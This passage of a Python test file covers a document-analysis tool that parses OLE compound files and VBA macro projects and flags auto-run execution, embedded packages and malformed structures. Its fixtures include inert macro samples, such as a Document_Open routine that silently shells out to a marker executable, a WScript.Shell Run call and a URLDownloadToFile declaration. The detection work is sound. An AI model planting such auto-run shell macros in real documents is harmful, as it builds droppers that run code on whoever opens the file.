    data_sectors = sum(-(-len(d) // SS) for _, d in regular)
    content = dir_sectors + minifat_sectors + mini_sectors + data_sectors
    fat_sectors, difat_sectors = 1, 0
    while fat_sectors * 128 < content + fat_sectors + difat_sectors:
        fat_sectors += 1
        difat_sectors = max(0, -(-(fat_sectors - 109) // 127))

    fat = [FATS] * fat_sectors + [0xFFFFFFFC] * difat_sectors
    layout = {"fat": list(range(fat_sectors)),
              "difat": list(range(fat_sectors, fat_sectors + difat_sectors))}

    def allocate(count):
        start = len(fat)
        fat.extend(list(range(start + 1, start + count)) + [END])
        return start

    layout["directory"] = allocate(dir_sectors)
    layout["minifat"] = allocate(minifat_sectors) if minifat_sectors else END
    if mini_sectors:
        entries[0]["start"] = allocate(mini_sectors)
        entries[0]["size"] = len(mini)
    for index, data in regular:
        entries[index]["start"] = allocate(-(-len(data) // SS))
    layout["entries"] = {e["name"]: (i, e["start"]) for i, e in enumerate(entries)}
    fat += [FREE] * (fat_sectors * 128 - len(fat))

    header = struct.pack("<8s16sHHHHH6sIIIIIIIII", bytes.fromhex("d0cf11e0a1b11ae1"),
                         b"\x00" * 16, 0x3E, 3, 0xFFFE, 9, 6, b"\x00" * 6, 0,
                         fat_sectors, layout["directory"], 0, 4096, layout["minifat"],
                         minifat_sectors, layout["difat"][0] if difat_sectors else END,
                         difat_sectors)
    header_ids = layout["fat"][:109]
    header += struct.pack("<109I", *(header_ids + [FREE] * (109 - len(header_ids))))
    difat = b""
    rest = layout["fat"][109:]
    for number, sid in enumerate(layout["difat"]):
        ids = rest[number * 127:(number + 1) * 127]
        following = layout["difat"][number + 1] if number + 1 < difat_sectors else END
        difat += struct.pack("<128I", *(ids + [FREE] * (127 - len(ids)) + [following]))

    def entry_bytes(e):
        name = e["name"].encode("utf-16-le")
        return struct.pack("<64sHBBIII16sIQQIQ", name + b"\x00\x00", len(name) + 2,
                           e["type"], 1, e["left"], e["right"], e["child"], e["clsid"],
                           0, 0, 0, e["start"], e["size"])

    directory = b"".join(entry_bytes(e) for e in entries)
    directory += b"\x00" * (dir_sectors * SS - len(directory))
    body = struct.pack(f"<{len(fat)}I", *fat)
    body = body[:fat_sectors * SS] + difat + body[fat_sectors * SS:] + directory
    if minifat_sectors:
        packed = struct.pack(f"<{len(minifat)}I", *minifat)
        body += packed + b"\xff" * (minifat_sectors * SS - len(packed))
    if mini_sectors:
        body += bytes(mini) + b"\x00" * (mini_sectors * SS - len(mini))
    for _, data in regular:
        body += data + b"\x00" * (-(-len(data) // SS) * SS - len(data))
    layout["sector_size"] = SS
    return header + body, layout


def _ole(report):
    return report.data["ole"]


def _structural(notes):
    """Problems with the container, leaving out what the Word text reader
    says about a `WordDocument` stream that is only filler here."""
    return [n for n in notes if not n.startswith("doc:")]


def _ole_findings(report):
    return {f["key"]: f for f in report.findings if f["key"].startswith("ole_")}


def _sector(layout, sid):
    return (sid + 1) * layout["sector_size"]


def _set_fat(blob, layout, sid, value):
    blob = bytearray(blob)
    struct.pack_into("<I", blob, _sector(layout, layout["fat"][sid // 128]) + (sid % 128) * 4, value)
    return bytes(blob)


def _set_entry(blob, layout, index, field, value):
    offsets = {"type": 66, "left": 68, "right": 72, "child": 76, "start": 116, "size": 120}
    fmt = {"type": "<B", "size": "<Q"}.get(field, "<I")
    blob = bytearray(blob)
    base = _sector(layout, layout["directory"] + index * 128 // 512) + (index * 128) % 512
    struct.pack_into(fmt, blob, base + offsets[field], value)
    return bytes(blob)


_MACRO_DOC = {"WordDocument": b"w" * 5000, "\x01CompObj": b"c" * 80,
              "Macros": {"PROJECT": b"p" * 300,
                         "VBA": {"dir": b"d" * 200, "_VBA_PROJECT": b"v" * 7,
                                 "Module1": b"m" * 9000}}}


def test_a_compound_file_is_listed_by_path_and_size(write):
    blob, _ = _cfb(_MACRO_DOC)
    data = _ole(analyse(write("letter.doc", blob)))

    assert data["kind"] == "word"
    assert data["version"] == 3
    streams = {s["path"]: s["size"] for s in data["streams"]}
    assert streams["WordDocument"] == 5000
    assert streams["Macros/VBA/Module1"] == 9000
    assert streams["Macros/VBA/dir"] == 200
    # Control characters are part of real stream names and never of a report.
    assert streams["CompObj"] == 80
    assert data["stream_count"] == 6 and data["storage_count"] == 2
    # The VBA streams here are filler, so only the project read complains.
    assert [n for n in data["parse_errors"] if not n.startswith(("vba:", "doc:"))] == []


def test_a_word_document_with_a_vba_project_is_reported(write):
    report = analyse(write("letter.doc", _cfb(_MACRO_DOC)[0]))
    finding = _ole_findings(report)["ole_macros"]

    assert finding["severity"] == "low"
    assert finding["discriminator"] == "word"
    assert "Macros/VBA" in finding["detail"]


def test_an_excel_project_is_found_where_excel_keeps_it(write):
    blob, _ = _cfb({"Workbook": b"b" * 5000, "_VBA_PROJECT_CUR": {
        "PROJECT": b"p" * 100, "VBA": {"dir": b"d" * 50, "_VBA_PROJECT": b"v" * 7}}})
    report = analyse(write("book.xls", blob))

    assert _ole(report)["kind"] == "excel"
    assert _ole(report)["vba_project"] == "_VBA_PROJECT_CUR/VBA"
    assert _ole_findings(report)["ole_macros"]["discriminator"] == "excel"


def test_vba_names_are_matched_without_case(write):
    """The format compares names without case, so Office does too."""
    blob, _ = _cfb({"WordDocument": b"w" * 600,
                    "macros": {"vba": {"DIR": b"d" * 50, "_vba_project": b"v" * 7}}})
    assert _ole(analyse(write("letter.doc", blob)))["vba_project"] == "macros/vba"


def test_a_bare_vba_project_is_not_reported_as_a_document_with_macros(write):
    """`vbaProject.bin` is a VBA project by definition, and the OOXML
    container it came from has already said so. Reporting it again would
    count one macro twice in every corpus rate."""
    blob, _ = _cfb({"PROJECT": b"p" * 100,
                    "VBA": {"dir": b"d" * 50, "_VBA_PROJECT": b"v" * 7}})
    report = analyse(write("vbaProject.bin", blob))

    assert _ole(report)["kind"] == "vba_project"
    assert _ole(report)["vba_project"] == "VBA"
    assert "ole_macros" not in _ole_findings(report)


def test_a_document_without_vba_reports_none(write):
    report = analyse(write("plain.doc", _cfb({"WordDocument": b"w" * 600,
                                               "1Table": b"t" * 700})[0]))
    assert _ole(report)["vba_project"] is None
    assert _ole_findings(report) == {}


@pytest.mark.parametrize("tree, kind", [
    ({"PowerPoint Document": b"p" * 600}, "powerpoint"),
    ({"Book": b"b" * 600}, "excel"),
    ({"__properties_version1.0": b"p" * 64, "__substg1.0_0037001F": b"s" * 64}, "outlook"),
    ({"Data": b"d" * 600}, None),
])
def test_a_compound_file_says_what_it_is(write, tree, kind):
    assert _ole(analyse(write("thing.bin", _cfb(tree)[0])))["kind"] == kind


def test_an_installer_is_known_by_its_class_id(write):
    clsid = bytes.fromhex("84100c0000000000c000000000000046")
    blob, _ = _cfb({"䡀㼿": b"x" * 600}, root_clsid=clsid)
    assert _ole(analyse(write("setup.msi", blob)))["kind"] == "msi"


def test_an_embedded_package_is_reported(write):
    """Packager's `Ole10Native` carries any file, shown as an icon and run
    by opening it: an executable in a document with no macro at all."""
    blob, _ = _cfb({"WordDocument": b"w" * 600, "ObjectPool": {
        "_1": {"\x01Ole10Native": b"n" * 6000}, "_2": {"\x01Ole10Native": b"n" * 100}}})
    finding = _ole_findings(analyse(write("invoice.doc", blob)))["ole_embedded_package"]

    assert finding["severity"] == "low"
    assert finding["evidence"][0]["value"] == 2


def test_an_encrypted_document_says_it_was_not_examined(write):
    """Nothing can see inside it, which is why a password in an email body is
    a delivery technique. The report must not read as a clean document."""
    blob, _ = _cfb({"EncryptionInfo": b"i" * 200, "EncryptedPackage": b"e" * 9000})
    report = analyse(write("invoice.docx", blob))

    assert _ole(report)["kind"] == "encrypted_ooxml"
    assert _ole_findings(report)["ole_encrypted"]["severity"] == "low"
    assert any("encrypted" in note for note in report.thin().values())


def test_a_chain_that_loops_is_stopped_and_said(write):
    blob, layout = _cfb({"WordDocument": b"w" * 5000})
    start = layout["entries"]["WordDocument"][1]
    blob = _set_fat(blob, layout, start + 3, start)
    data = _ole(analyse(write("loop.doc", blob)))

    assert any("loops" in note for note in data["parse_errors"])
    assert any("claims 5000 bytes" in note for note in data["parse_errors"])


def test_a_chain_that_leaves_the_file_is_stopped_and_said(write):
    blob, layout = _cfb({"WordDocument": b"w" * 5000})
    start = layout["entries"]["WordDocument"][1]
    blob = _set_fat(blob, layout, start, 0x00FFFFFF)
    data = _ole(analyse(write("away.doc", blob)))

    assert any("points past the end" in note for note in data["parse_errors"])


def test_a_mini_chain_that_loops_is_stopped_and_said(write):
    blob, layout = _cfb({"WordDocument": b"w" * 600})
    blob = bytearray(blob)
    # The first mini FAT entry points at itself.
    struct.pack_into("<I", blob, _sector(layout, layout["minifat"]), 0)
    data = _ole(analyse(write("mini.doc", bytes(blob))))

    assert any("loops" in note for note in data["parse_errors"])


def test_a_sibling_pointer_back_into_the_tree_is_not_followed(write):
    blob, layout = _cfb({"A": b"a" * 600, "B": b"b" * 600})
    index = layout["entries"]["B"][0]
    blob = _set_entry(blob, layout, index, "right", layout["entries"]["A"][0])
    data = _ole(analyse(write("cycle.doc", blob)))

    assert data["stream_count"] == 2
    assert any("reachable twice" in note for note in data["parse_errors"])


def test_a_storage_that_contains_itself_is_not_followed(write):
    blob, layout = _cfb({"S": {"x": b"x" * 600}})
    index = layout["entries"]["S"][0]
    blob = _set_entry(blob, layout, index, "child", index)
    data = _ole(analyse(write("self.doc", blob)))

    assert any("reachable twice" in note for note in data["parse_errors"])


def test_a_pointer_outside_the_directory_is_said(write):
    blob, layout = _cfb({"A": b"a" * 600})
    blob = _set_entry(blob, layout, layout["entries"]["A"][0], "left", 9999)
    data = _ole(analyse(write("away.doc", blob)))

    assert any("leaves the directory" in note for note in data["parse_errors"])


def test_storages_nested_without_end_stop_at_a_depth(write):
    tree = {"leaf": b"x" * 600}
    for _ in range(80):
        tree = {"s": tree}
    data = _ole(analyse(write("deep.doc", _cfb(tree)[0])))

    assert any("nested deeper" in note for note in data["parse_errors"])


def test_a_header_claiming_a_billion_fat_sectors_costs_nothing(write):
    blob = bytearray(_cfb({"WordDocument": b"w" * 5000})[0])
    struct.pack_into("<I", blob, 44, 1_000_000_000)
    tracemalloc.start()
    data = _ole(analyse(write("claim.doc", bytes(blob))))
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()

    assert any("1000000000 FAT sectors" in note for note in data["parse_errors"])
    assert peak < 16 * 1048576


def test_streams_sharing_one_chain_cannot_multiply_the_work(write):
    """A valid file walks each sector once. A file whose entries all point at
    one long chain would make a per-stream walk cost entries times sectors,
    so the walk spends from one budget sized from the file."""
    blob, layout = _cfb({f"s{n}": (b"x" * 51200 if n == 0 else b"y" * 4096)
                         for n in range(300)})
    start = layout["entries"]["s0"][1]
    for n in range(1, 300):
        index = layout["entries"][f"s{n}"][0]
        blob = _set_entry(blob, layout, index, "start", start)
        blob = _set_entry(blob, layout, index, "size", 51200)
    data = _ole(analyse(write("shared.doc", blob)))

    assert any("budget" in note for note in data["parse_errors"])


def test_a_stream_claiming_more_than_its_chain_is_said(write):
    blob, layout = _cfb({"WordDocument": b"w" * 5000})
    blob = _set_entry(blob, layout, layout["entries"]["WordDocument"][0], "size", 50000)
    data = _ole(analyse(write("short.doc", blob)))

    assert any("claims 50000 bytes and its chain holds 5120" in note
               for note in data["parse_errors"])


def test_a_version_3_size_ignores_the_undefined_high_half(write):
    """Real version 3 files carry garbage there. Reading it invents sizes."""
    blob, layout = _cfb({"WordDocument": b"w" * 5000})
    index = layout["entries"]["WordDocument"][0]
    blob = _set_entry(blob, layout, index, "size", (0xDEAD << 32) | 5000)
    data = _ole(analyse(write("v3.doc", blob)))

    assert data["streams"][0]["size"] == 5000
    assert _structural(data["parse_errors"]) == []


def test_the_directory_is_read_up_to_a_limit(write):
    blob, _ = _cfb({f"s{n}": b"x" * 64 for n in range(40)})
    data = _ole(analyse(write("many.doc", blob),
                        config={**DEFAULT_CONFIG, "ole_max_directory_entries": 10}))
    assert any("more than 10 entries" in note for note in data["parse_errors"])


def test_the_stream_list_is_capped_and_says_so(write):
    blob, _ = _cfb({f"s{n}": b"x" * 64 for n in range(40)})
    data = _ole(analyse(write("many.doc", blob),
                        config={**DEFAULT_CONFIG, "ole_max_listed_streams": 5}))

    assert len(data["streams"]) == 5
    assert data["stream_count"] == 40
    assert data["truncated"] is True
    assert any("list is partial" in note for note in data["parse_errors"])


def test_an_entry_the_tree_cannot_reach_is_counted(write):
    blob, layout = _cfb({"A": b"a" * 600, "B": b"b" * 600})
    blob = _set_entry(blob, layout, layout["entries"]["A"][0], "right", 0xFFFFFFFF)
    assert _ole(analyse(write("orphan.doc", blob)))["unreachable"] == 1


def test_a_stream_name_cannot_put_a_terminal_escape_in_a_report(write):
    blob, _ = _cfb({"WordDocument": b"w" * 600, "x\x1b[2Jy": b"z" * 600})
    report = analyse(write("escape.doc", blob))
    # Checked on the value, not on JSON, which spells ESC as an escape.
    assert "x[2Jy" in {s["path"] for s in _ole(report)["streams"]}


def test_a_truncated_compound_file_is_read_as_far_as_it_goes(write):
    blob, _ = _cfb(_MACRO_DOC)
    data = _ole(analyse(write("cut.doc", blob[:3000])))

    assert data["stream_count"] == 6
    assert any("claims 5000 bytes and its chain holds 0" in note
               for note in data["parse_errors"])


def test_a_file_of_broken_streams_does_not_flood_the_report(write):
    blob, layout = _cfb({f"s{n}": b"x" * 600 for n in range(200)})
    for n in range(200):
        blob = _set_entry(blob, layout, layout["entries"][f"s{n}"][0], "size", 99999)
    data = _ole(analyse(write("flood.doc", blob)))

    assert len(data["parse_errors"]) == 51
    assert data["parse_errors"][-1].startswith("and ")


def test_a_file_that_is_not_a_compound_file_is_an_error_not_a_crash(write):
    blob = bytearray(_cfb({"A": b"a" * 600})[0])
    struct.pack_into("<H", blob, 28, 0x1234)
    report = analyse(write("bad.doc", bytes(blob)))

    assert "byte order" in report.errors["ole"]


def test_a_vba_project_inside_a_docm_is_read_as_one(write):
    """The `vbaProject.bin` in every macro-enabled OOXML document is a
    compound file, so the member is now read as one. The container reports
    the macros; the member says what the project holds."""
    project, _ = _cfb({"PROJECT": b"p" * 100,
                       "VBA": {"dir": b"d" * 50, "_VBA_PROJECT": b"v" * 7}})
    parts = [p for p in _OOXML_PARTS] + [("word/vbaProject.bin", project)]
    report = analyse(write("report.docm", _zip_bytes(parts)))
    member = next(child for child in report.children
                  if child.data.get("ole"))

    assert member.data["ole"]["kind"] == "vba_project"
    assert "ooxml_macros" in {f["key"] for f in report.findings}
    assert "ole_macros" not in {f["key"] for f in member.findings}


def test_the_reader_agrees_with_olefile(write):
    """`olefile` is the reference and not a dependency. Where it is installed
    the two must list the same streams with the same sizes."""
    olefile = pytest.importorskip("olefile")
    blob, _ = _cfb({**_MACRO_DOC, "ObjectPool": {"_1": {"\x01Ole10Native": b"n" * 6000}}})
    path = write("letter.doc", blob)
    ours = {s["path"]: s["size"] for s in _ole(analyse(path))["streams"]}
    handle = olefile.OleFileIO(str(path))
    theirs = {"/".join(p).translate({c: None for c in range(32)}): handle.get_size("/".join(p))
              for p in handle.listdir(streams=True, storages=False)}
    handle.close()
    assert ours == theirs


def test_a_compound_file_too_large_for_the_header_table_is_read_whole():
    """Past 109 FAT sectors, about 7 MB, the rest of the table is listed in a
    chain of DIFAT sectors, 127 at a time. Every real document that size uses
    the first; this one is large enough to need the chain to continue."""
    blob, layout = _cfb({"WordDocument": b"w" * 16_000_000, "1Table": b"t" * 5000})
    assert len(layout["difat"]) == 2
    data = ole_module.describe(blob)

    assert {s["path"]: s["size"] for s in data["streams"]} == {
        "WordDocument": 16_000_000, "1Table": 5000}
    assert _structural(data["parse_errors"]) == []


def test_a_claimed_fat_is_read_only_as_far_as_the_file_could_use():
    blob, _ = _cfb({"WordDocument": b"w" * 7_500_000})
    blob = bytearray(blob)
    struct.pack_into("<I", blob, 44, 1_000_000_000)
    compound = ole_module.CompoundFile(bytes(blob), 8192)

    needed = -(-compound.sector_count // 128) + 1
    assert len(compound._fat) <= needed


def test_a_corpus_says_which_kind_of_compound_file_it_held(tmp_path):
    benign = tmp_path / "benign"
    benign.mkdir()
    (benign / "a.doc").write_bytes(_cfb({"WordDocument": b"w" * 600})[0])
    (benign / "b.xls").write_bytes(_cfb({"Workbook": b"b" * 600})[0])
    (benign / "c.bin").write_bytes(_cfb({"Data": b"d" * 600})[0])
    result = corpus_module.scan_corpus(tmp_path)

    assert result.families["benign"] == {"ole-word": 1, "ole-excel": 1, "ole": 1}


# VBA source, read out of the project
#
# Fixtures are compressed by a writer here that was checked against
# oletools in both directions, and the source this reads was compared with
# what olevba extracts from the same files.

def _ovba_compress(data):
    """MS-OVBA 2.4.1 compression: greedy, longest match first, so the copy
    tokens a real project carries are exercised and not only literals."""
    out = bytearray(b"\x01")
    for chunk_start in range(0, len(data), 4096):
        chunk = data[chunk_start:chunk_start + 4096]
        body = bytearray()
        pos = 0
        while pos < len(chunk):
            flag_index = len(body)
            body.append(0)
            flags = 0
            for bit in range(8):
                if pos >= len(chunk):
                    break
                bits = max((pos - 1).bit_length(), 4)
                max_len, max_off = (0xFFFF >> bits) + 3, 1 << (16 - bits)
                best_len = best_off = 0
                for off in range(1, min(pos, max_off) + 1):
                    length = 0
                    while (length < max_len and pos + length < len(chunk)
                           and chunk[pos + length - off] == chunk[pos + length]):
                        length += 1
                    if length > best_len:
                        best_len, best_off = length, off
                        if length == max_len:
                            break
                if best_len >= 3:
                    body += struct.pack("<H", ((best_off - 1) << (16 - bits)) | (best_len - 3))
                    flags |= 1 << bit
                    pos += best_len
                else:
                    body.append(chunk[pos])
                    pos += 1
            body[flag_index] = flags
        if len(body) > 4096:
            # Stored raw, which the format allows only for a whole chunk: a
            # raw chunk is always 4096 bytes. Real source is text and never
            # needs it short; a fixture that would is a fixture mistake.
            assert len(chunk) == 4096, "an incompressible final chunk"
            out += struct.pack("<H", 0x3FFF) + chunk
        else:
            out += struct.pack("<H", 0xB000 | (len(body) - 1)) + body
    return bytes(out)


def _record(ident, body=b""):
    return struct.pack("<HI", ident, len(body)) + body


def _vba_storage(modules, code_page=1252, pcode=b"\x01\x16\x03\x00" + b"\x00" * 60,
                 version=0xFFFF):
    """A `VBA` storage: a `dir` stream naming `modules` and one stream each.

    `modules` maps a module name to (source text, kind), kind being
    "procedural" or "document". Source sits after `pcode`, as Office puts it.
    """
    records = (_record(0x0001, struct.pack("<I", 1)) + _record(0x0002, struct.pack("<I", 0x409))
               + _record(0x0014, struct.pack("<I", 0x409))
               + _record(0x0003, struct.pack("<H", code_page))
               + _record(0x0004, b"VBAProject") + _record(0x0005) + _record(0x0040)
               + _record(0x0006) + _record(0x003D) + _record(0x0007, b"\x00" * 4)
               + _record(0x0008, b"\x00" * 4)
               # PROJECTVERSION: a size of 4 and six bytes, as the format says.
               + struct.pack("<HI", 0x0009, 4) + struct.pack("<IH", 1, 2)
               + _record(0x000C) + _record(0x003C)
               + _record(0x000F, struct.pack("<H", len(modules)))
               + _record(0x0013, b"\xff\xff"))
    storage = {}
    for name, (source, kind) in modules.items():
        encoded = name.encode("cp1252", "replace")
        records += (_record(0x0019, encoded) + _record(0x0047, name.encode("utf-16-le"))
                    + _record(0x001A, encoded) + _record(0x0032, name.encode("utf-16-le"))
                    + _record(0x001C) + _record(0x0048)
                    + _record(0x0031, struct.pack("<I", len(pcode)))
                    + _record(0x001E, b"\x00" * 4) + _record(0x002C, b"\xff\xff")
                    + _record(0x0021 if kind == "procedural" else 0x0022) + _record(0x002B))
        text = source.encode("cp1252") if isinstance(source, str) else source
        storage[name] = pcode + _ovba_compress(text)
    records += _record(0x0010)
    storage["dir"] = _ovba_compress(records)
    # 0xFFFF is what MS-OVBA says a writer stores: "recompile from source".
    storage["_VBA_PROJECT"] = struct.pack("<HHBH", 0x61CC, version, 0, 0)
    return storage


def _macro_doc(modules, **kwargs):
    project = b'ID="{00000000-0000-0000-0000-000000000000}"\r\n' + b"".join(
        (b"Module=" if kind == "procedural" else b"Document=") + name.encode() + b"\r\n"
        for name, (_, kind) in modules.items())
    return {"WordDocument": b"w" * 5000, "Macros": {
        "PROJECT": project, "PROJECTwm": b"\x00\x00",
        "VBA": _vba_storage(modules, **kwargs)}}


_DROPPER = ('Attribute VB_Name = "ThisDocument"\r\n'
            "Private Sub Document_Open()\r\n"
            '  Shell "calc_marker_7731.exe", vbHide\r\nEnd Sub\r\n')
_AUTO_ONLY = ('Attribute VB_Name = "ThisWorkbook"\r\n'
              "Private Sub Workbook_Open()\r\n  Sheets(1).Calculate\r\nEnd Sub\r\n")
_SHELL_ONLY = ('Attribute VB_Name = "Module1"\r\n'
               'Sub RunReport()\r\n  Shell "notepad.exe"\r\nEnd Sub\r\n')


def _vba(report):
    return report.data["ole"]["vba"]


def _vba_findings(report):
    return {f["key"]: f for f in report.findings if f["key"].startswith("vba_")}


def _macro_report(write, modules, name="letter.doc", config=None, **kwargs):
    blob, _ = _cfb(_macro_doc(modules, **kwargs))
    return analyse(write(name, blob), config=config)


def test_vba_source_is_read_out_of_every_module(write):
    report = _macro_report(write, {"ThisDocument": (_DROPPER, "document"),
                                   "Module1": (_SHELL_ONLY, "procedural")})
    modules = {m["name"]: m for m in _vba(report)["modules"]}

    assert modules["ThisDocument"]["kind"] == "document"
    assert modules["Module1"]["kind"] == "procedural"
    assert modules["ThisDocument"]["source_bytes"] == len(_DROPPER)
    assert modules["ThisDocument"]["sha256"] == hashlib.sha256(_DROPPER.encode()).hexdigest()
    assert _vba(report)["code_page"] == 1252
    assert _structural(report.data["ole"]["parse_errors"]) == []


def test_a_macro_that_shells_out_on_open_reaches_the_gate(write):
    report = _macro_report(write, {"ThisDocument": (_DROPPER, "document")})
    findings = _vba_findings(report)

    assert findings["vba_autorun_execution"]["severity"] == "medium"
    assert "Document_Open" in findings["vba_autorun_execution"]["detail"]
    assert "Shell" in findings["vba_autorun_execution"]["detail"]
    assert findings["vba_auto_exec"]["severity"] == "low"
    assert findings["vba_execution"]["severity"] == "low"
    assert at_gate(report, "medium")


def test_the_source_never_reaches_the_report(write):
    """It is sample content. A finding names entries from this module's
    lists; the line they were on stays in the sample."""
    report = _macro_report(write, {"ThisDocument": (_DROPPER, "document")})
    text = json.dumps({"data": report.data, "findings": report.findings}, default=str)

    assert "calc_marker_7731" not in text
    assert "vbHide" not in text


def test_a_macro_that_runs_on_open_and_nothing_else_stays_low(write):
    """A workbook that recalculates when it opens is ordinary."""
    report = _macro_report(write, {"ThisWorkbook": (_AUTO_ONLY, "document")})
    findings = _vba_findings(report)

    assert set(findings) == {"vba_auto_exec"}
    assert not at_gate(report, "medium")


def test_a_macro_that_shells_out_on_a_click_stays_low(write):
    report = _macro_report(write, {"Module1": (_SHELL_ONLY, "procedural")})
    assert set(_vba_findings(report)) == {"vba_execution"}


def test_the_trigger_and_the_call_may_be_in_different_modules(write):
    """`Document_Open` calling a routine in another module is the usual
    shape, so the gate key is about the project, not one module."""
    opener = ('Attribute VB_Name = "ThisDocument"\r\n'
              "Private Sub Document_Open()\r\n  RunReport\r\nEnd Sub\r\n")
    report = _macro_report(write, {"ThisDocument": (opener, "document"),
                                   "Module1": (_SHELL_ONLY, "procedural")})
    assert "vba_autorun_execution" in _vba_findings(report)


def test_a_trigger_is_a_declaration_not_a_mention(write):
    source = ('Attribute VB_Name = "Module1"\r\n'
              "' Do not add an AutoOpen here, see Document_Open in the template\r\n"
              "Sub Helper()\r\n  Call AutoOpenHelper\r\n  MsgBox \"Sub AutoOpen\"\r\nEnd Sub\r\n")
    report = _macro_report(write, {"Module1": (source, "procedural")})
    assert _vba(report)["auto_exec"] == []


@pytest.mark.parametrize("declaration", [
    "Sub AutoOpen()", "Public Sub autoopen()", "Private Sub Document_Open()",
    "Function Auto_Open()", "  Private Static Sub Workbook_Open ( )",
])
def test_triggers_are_matched_however_they_are_declared(write, declaration):
    source = f'Attribute VB_Name = "M"\r\n{declaration}\r\nEnd Sub\r\n'
    assert _vba(_macro_report(write, {"M": (source, "procedural")}))["auto_exec"]


def test_capability_is_reported_as_information(write):
    source = ('Attribute VB_Name = "Module1"\r\n'
              'Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" () As Long\r\n'
              "Sub Fetch()\r\nEnd Sub\r\n")
    finding = _vba_findings(_macro_report(write, {"Module1": (source, "procedural")}))["vba_capability"]

    assert finding["severity"] == "info"
    assert "URLDownloadToFile" in finding["detail"]
    assert "Declare Lib" in finding["detail"]


def test_an_excel_workbook_open_is_found(write):
    blob, _ = _cfb({"Workbook": b"b" * 5000, "_VBA_PROJECT_CUR": {
        "PROJECT": b"Document=ThisWorkbook\r\n",
        "VBA": _vba_storage({"ThisWorkbook": (_AUTO_ONLY + 'Sub X()\r\n CreateObject("WScript.Shell").Run "x"\r\nEnd Sub\r\n',
                                              "document")})}})
    findings = _vba_findings(analyse(write("book.xls", blob)))
    assert "vba_autorun_execution" in findings


def test_the_project_inside_a_docm_is_read_and_its_container_is_held(write):
    """The `vbaProject.bin` of a macro OOXML document is where its source
    lives, and a member's severity is its container's."""
    project, _ = _cfb({"PROJECT": b"Document=ThisDocument\r\n",
                       "VBA": _vba_storage({"ThisDocument": (_DROPPER, "document")})})
    report = analyse(write("report.docm", _zip_bytes(_OOXML_PARTS + [("word/vbaProject.bin", project)])))
    member = next(child for child in report.children if child.data.get("ole"))

    assert member.data["ole"]["kind"] == "vba_project"
    assert "vba_autorun_execution" in _vba_findings(member)
    assert at_gate(report, "medium")


def test_a_module_that_decompresses_past_its_cap_says_so(write):
    """Three bytes of copy token are 4096 bytes of output, so the output is
    capped, and a module cut at the cap does not read as complete."""
    bomb = 'Attribute VB_Name = "M"\r\n' + "A" * 2_000_000
    report = _macro_report(write, {"M": (bomb, "procedural")},
                           config={**DEFAULT_CONFIG, "vba_max_module_bytes": 65536})
    data = report.data["ole"]

    assert _vba(report)["modules"][0]["source_bytes"] == 65536
    assert _vba(report)["truncated"] is True
    assert any("source cut at 65536 bytes" in note for note in data["parse_errors"])


def test_the_project_cap_holds_across_modules(write):
    modules = {f"M{n}": (f'Attribute VB_Name = "M{n}"\r\n' + "B" * 40000, "procedural")
               for n in range(5)}
    report = _macro_report(write, modules,
                           config={**DEFAULT_CONFIG, "vba_max_source_bytes": 100000})

    assert sum(m["source_bytes"] for m in _vba(report)["modules"]) <= 100000
    assert _vba(report)["truncated"] is True


def test_the_module_count_is_capped(write):
    modules = {f"M{n}": (f'Attribute VB_Name = "M{n}"\r\n', "procedural") for n in range(6)}
    report = _macro_report(write, modules, config={**DEFAULT_CONFIG, "vba_max_modules": 3})

    assert len(_vba(report)["modules"]) == 3
    assert any("more than 3 modules" in note for note in report.data["ole"]["parse_errors"])


def test_a_stream_above_the_read_limit_is_not_read(write):
    report = _macro_report(write, {"M": (_SHELL_ONLY, "procedural")},
                           config={**DEFAULT_CONFIG, "vba_max_stream_bytes": 4096},
                           pcode=b"\x00" * 9000)
    notes = report.data["ole"]["parse_errors"]
    assert any("above vba_max_stream_bytes" in note for note in notes)


def test_a_module_without_its_stream_is_said(write):
    tree = _macro_doc({"Module1": (_SHELL_ONLY, "procedural")})
    del tree["Macros"]["VBA"]["Module1"]
    report = analyse(write("letter.doc", _cfb(tree)[0]))
    assert any("no stream of that name" in note for note in report.data["ole"]["parse_errors"])


def test_a_source_offset_outside_the_stream_is_said(write):
    tree = _macro_doc({"Module1": (_SHELL_ONLY, "procedural")})
    tree["Macros"]["VBA"]["Module1"] = b"\x00" * 20
    report = analyse(write("letter.doc", _cfb(tree)[0]))
    assert any("offset is outside" in note for note in report.data["ole"]["parse_errors"])


def test_a_corrupt_dir_stream_is_said_and_not_fatal(write):
    tree = _macro_doc({"Module1": (_SHELL_ONLY, "procedural")})
    tree["Macros"]["VBA"]["dir"] = b"\x02garbage"
    report = analyse(write("letter.doc", _cfb(tree)[0]))

    assert report.data["ole"]["vba_project"] == "Macros/VBA"
    assert any("dir stream" in note for note in report.data["ole"]["parse_errors"])
    assert "ole_macros" in _ole_findings(report)


def test_a_module_name_cannot_put_a_terminal_escape_in_a_report(write):
    report = _macro_report(write, {"M\x1b[2J": (_SHELL_ONLY, "procedural")})
    # Checked on the value, not on JSON, which spells ESC as an escape.
    assert [m["name"] for m in _vba(report)["modules"]] == ["M[2J"]


def test_a_module_is_named_by_its_unicode_record(write):
    """The MBCS name is in the project's code page, which may not hold the
    name at all; the UTF-16 record beside it does."""
    report = _macro_report(write, {"\u041c\u043e\u0434\u0443\u043b\u044c": (_SHELL_ONLY, "procedural")})
    assert [m["name"] for m in _vba(report)["modules"]] == ["\u041c\u043e\u0434\u0443\u043b\u044c"]


def test_decompression_round_trips_what_the_writer_compresses():
    texts = [b"", b"a", b"abcabcabcabc", b"Sub AutoOpen()\r\n" * 500,
             bytes(range(256)) * 16 + b"tail after a raw chunk"]
    for text in texts:
        assert vba_module.decompress(_ovba_compress(text), 1 << 30) == (text, False)


def test_a_copy_token_reaching_before_its_chunk_is_refused():
    # Flag byte with bit 0 set: the first token is a copy, with nothing yet
    # decompressed for it to copy from.
    chunk = b"\x01" + struct.pack("<H", 0x0000)
    container = b"\x01" + struct.pack("<H", 0xB000 | (len(chunk) - 1)) + chunk
    with pytest.raises(vba_module.DecompressionError, match="before its chunk"):
        vba_module.decompress(container, 1 << 20)


def test_a_container_without_its_signature_is_refused():
    with pytest.raises(vba_module.DecompressionError, match="container signature"):
        vba_module.decompress(b"\x00" + struct.pack("<H", 0xB002) + b"\x00abc", 1 << 20)


def test_a_chunk_with_the_wrong_signature_is_refused():
    with pytest.raises(vba_module.DecompressionError, match="signature"):
        vba_module.decompress(b"\x01" + struct.pack("<H", 0x0005) + b"abc", 1 << 20)


def test_the_dir_stream_is_read_past_the_version_record():
    """PROJECTVERSION says 4 bytes and carries 6. Trusting it reads every
    record after it two bytes out of step, and finds no modules."""
